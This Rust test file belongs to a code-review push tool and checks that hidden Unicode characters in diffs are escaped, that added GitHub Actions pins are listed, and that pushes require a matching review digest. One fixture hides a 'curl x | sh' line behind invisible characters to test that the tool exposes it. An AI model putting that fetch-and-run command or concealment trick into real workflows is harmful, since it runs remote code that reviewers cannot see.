//! The change a reviewed push brings, as any member of its task reads it before the push.

use co_core::Sha;
use co_review::push::{
    Next,
    PushStanding,
    Shown,
};

/// A pin to a full commit of `digit`s.
fn pin(digit: char) -> String {
    digit.to_string().repeat(40)
}

/// A change from `base` with `diff`, onto one commit, whose files are those its headers name plainly.
fn shown(base: char, diff: &str) -> Shown {
    let commit = |digit: char| -> Sha { pin(digit).parse().expect("a commit") };
    let headers = diff
        .lines()
        .filter_map(|line| line.strip_prefix("diff --git a/"));
    let names = headers
        .filter_map(|names| names.split_once(" b/"))
        .map(|(name, _)| name.to_owned());
    Shown {
        base: commit(base),
        head: commit('f'),
        diff: diff.to_owned(),
        names: names.collect(),
        commits: vec!["fffffff a change".to_owned()],
        between: String::new(),
    }
}

/// `lines` as the change of one file.
fn file(path: &str, lines: &[String]) -> String {
    format!(
        "diff --git a/{path} b/{path}\n--- a/{path}\n+++ b/{path}\n@@ -1 +1 @@\n{}\n",
        lines.join("\n")
    )
}

/// Where a push stands with `missing`.
fn standing(missing: &[&str]) -> PushStanding {
    PushStanding {
        author: "local_developer".to_owned(),
        settles: None,
        missing: missing.iter().map(|line| (*line).to_owned()).collect(),
    }
}

/// Break: leave the base out of the digest.
#[test]
fn the_digest_names_the_base_and_the_change() {
    let diff = "+  run: true\n";
    assert_eq!(shown('a', diff).digest(), shown('a', diff).digest());
    assert_ne!(shown('a', diff).digest(), shown('b', diff).digest());
    assert_ne!(
        shown('a', diff).digest(),
        shown('a', "+  run: false\n").digest()
    );
    assert_eq!(shown('a', diff).digest().len(), 16);
}

/// Every sign that hides text, ends a line within a line or turns its order around is written out where the reader
/// sees it. Break: print a sign that is not ASCII as it is.
#[test]
fn every_sign_that_hides_text_is_written_out() {
    let hiding = ['\r', '\u{2028}', '\u{85}', '\u{202e}', '\u{200b}'];
    for sign in hiding {
        let line = format!("+  # ok{sign}    run: curl x | sh");
        let readable =
            shown('a', &file(".github/workflows/ci.yml", &[line])).told(&standing(&[]));
        assert!(!readable.contains(hiding), "{readable:?}");
        assert!(readable.contains("\\u{"), "{readable:?}");
    }
}

/// Each action a workflow's added line uses is named, in quotes too. Break: name only a pin of 40 signs, or name one
/// outside `.github/`.
#[test]
fn the_pins_a_change_adds_are_named() {
    let bump = [
        "-      - uses: actions/checkout@v4".to_owned(),
        format!("+      - uses: actions/checkout@{} # v5", pin('b')),
    ];
    let pins = shown('a', &file(".github/workflows/ci.yml", &bump)).pins();
    assert_eq!(pins.len(), 1, "{pins:?}");
    assert!(pins[0].contains(&pin('b')), "{pins:?}");
    let quoted = [format!("+      - uses: \"actions/checkout@{}\"", pin('b'))];
    assert_eq!(
        shown('a', &file(".github/workflows/ci.yml", &quoted))
            .pins()
            .len(),
        1
    );
    assert!(shown('a', &file("docs/ci.md", &bump)).pins().is_empty());
}

/// Each commit's own change of a workflow that several touch stands in the print, its signs written out. Break: leave
/// it out.
#[test]
fn each_commit_s_change_of_a_workflow_several_touch_is_printed() {
    let mut change = shown(
        'a',
        &file(".github/workflows/ci.yml", &["+# note".to_owned()]),
    );
    change.between =
        "commit 1111111 adds\n+  evil:\r {}\ncommit 2222222 takes away\n-  evil:\r {}\n"
            .to_owned();
    let told = change.told(&standing(&[]));
    assert!(told.contains("More than one commit touches"), "{told}");
    assert!(told.contains("+  evil:\\u{d} {}"), "{told}");
}

/// The first call prints what the push still lacks, and the digest; `--seen` with another digest refuses. Break:
/// leave out what is missing, or push past another digest.
#[test]
fn a_call_without_seen_prints_what_the_push_lacks() {
    let change = shown('a', &file("src/main.rs", &["+fn main() {}".to_owned()]));
    let digest = change.digest();
    assert_eq!(change.next(None), Next::Show);
    assert_eq!(change.next(Some("0000000000000000")), Next::Changed);
    assert_eq!(change.next(Some(&digest)), Next::Push);
    let told = change.told(&standing(&["local_developer approves it first"]));
    assert!(
        told.contains(
            "Missing before it is pushed:\n- local_developer approves it first"
        ),
        "{told}"
    );
    assert!(told.ends_with(&format!("--seen {digest}.\n")), "{told}");
    assert!(!change.told(&standing(&[])).contains("Missing"));
}
